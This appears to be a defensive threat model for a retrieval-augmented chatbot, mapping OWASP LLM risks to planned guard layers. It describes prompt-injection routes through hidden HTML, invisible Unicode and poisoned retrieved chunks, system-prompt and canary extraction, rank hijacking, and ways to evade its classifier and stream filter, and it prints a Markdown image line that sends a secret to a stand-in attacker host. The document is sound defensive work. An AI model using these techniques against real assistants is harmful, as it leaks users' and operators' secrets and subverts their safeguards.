# RAG-Brain v2 — Threat Model (OWASP LLM Top 10 2026)

## 1. Assets & Trust Boundaries

- **Protected Assets:**
  1. System prompt instructions (`src/llm/prompts.ts`) and per-run canary secrets (eval benchmark).
  2. Integrity and groundedness of user-facing answers and `[n]` source citations (`src/app/api/chat/route.ts`).
  3. Prod Qdrant collection (`knowledge_base`), Neon Postgres state (`sync_state`, `document_registry`, `query_log`), and API quotas (Groq, Cohere, Voyage).
- **Untrusted Inputs:**
  - External workspace content ingested from Confluence HTML (`body.storage.value`), Notion rich text blocks, and Slack messages/threads.
  - User query (`query`) and client-supplied conversation `history` (`POST /api/chat`).
  - Retrieved chunks (`RetrievedChunk[]`) returned from Qdrant and Cohere Rerank.

## 2. Threat Matrix

| OWASP ID | Threat Category | Concrete Attack Vector in RAG-Brain | Entry Point(s) | Planned Defense Layer |
| :--- | :--- | :--- | :--- | :--- |
| `LLM01` | Indirect & Direct Prompt Injection | Hidden HTML (`display:none`, `opacity:0`, `font-size:0`, HTML comments, `<script>`/`<style>`) converted to visible text by `turndown`; Slack thread-piggyback directives; Notion zero-width (`U+200B`–`U+200D`, `U+FEFF`) & Unicode tag chars (`U+E0000`–`U+E007F`); split-chunk boundary payloads; multi-turn `history`/HyDE hijack | `confluence.ts`, `notion.ts`, `slack.ts`, `expander.ts`, `prompts.ts` | **L1** Sanitizer + **L2** `llama-prompt-guard-2-86m` (`<=450`-tok window) + **L3** Extractive Compression & Nonce Spotlighting |
| `LLM02` / `LLM08` | Sensitive Information & Context Disclosure | Prompt extraction asking the model to print system rules (`prompts.ts`) or embedded canary tokens from system/context instructions | `generator.ts`, `prompts.ts`, `chat/route.ts` | **L2** Query Prompt Guard + **L3** `system_policy_addendum` + **L4** Canary & policy-leak stream filter |
| `LLM09` | Vector & Embedding Weaknesses | BM25 keyword stuffing (`search.ts` sparse/fallback) + Cohere `rerank-v3.5` rank hijacking (`reranker.ts`) pushing poisoned chunks into Top-6 | `search.ts`, `reranker.ts`, `retriever.ts` | **L2** CRAG relevance/quarantine gate + `0`-safe-chunk refusal fallback |
| `LLM10` | Improper Output Handling | Streaming Markdown image exfiltration (`![x](https://attacker.invalid/?d=SECRET)`), unapproved external links, or fabricated `[n]` citations | `generator.ts`, `chat/route.ts`, `page.tsx` | **L4** Sliding-buffer streaming `output-guard.ts` blocking unapproved URLs/images & out-of-bounds `[n]` |

## 3. Isolation & Operational Controls

1. **Prod Vector Isolation:** All adversarial ingestion and evaluation runs must set `QDRANT_COLLECTION_NAME=rag_brain_security_eval`, leaving `knowledge_base` untouched.
2. **Neon DB Protection:** `scripts/ingest-adversarial.ts` must upsert directly to Qdrant and never mutate production `sync_state` or `document_registry` tables.
3. **Feature-Gated Rollout:** Runtime defenses (`L1`–`L4`) and `SecurityInspector.tsx` (`NEXT_PUBLIC_ENABLE_SECURITY_INSPECTOR=true`) remain flag-gated so production `/api/chat` and UI behavior are preserved when disabled.
4. **Residual Risks (Tracked for Slice 5 Adaptive Bypasses):**
   - Paraphrased/semantic payloads without explicit trigger tokens evading `L2` classifier thresholds.
   - Multi-chunk split payloads reassembling across `1024`-char / `128`-overlap boundaries.
   - Homoglyph or base64-encoded exfiltration tokens split across stream buffer boundaries in `L4`.
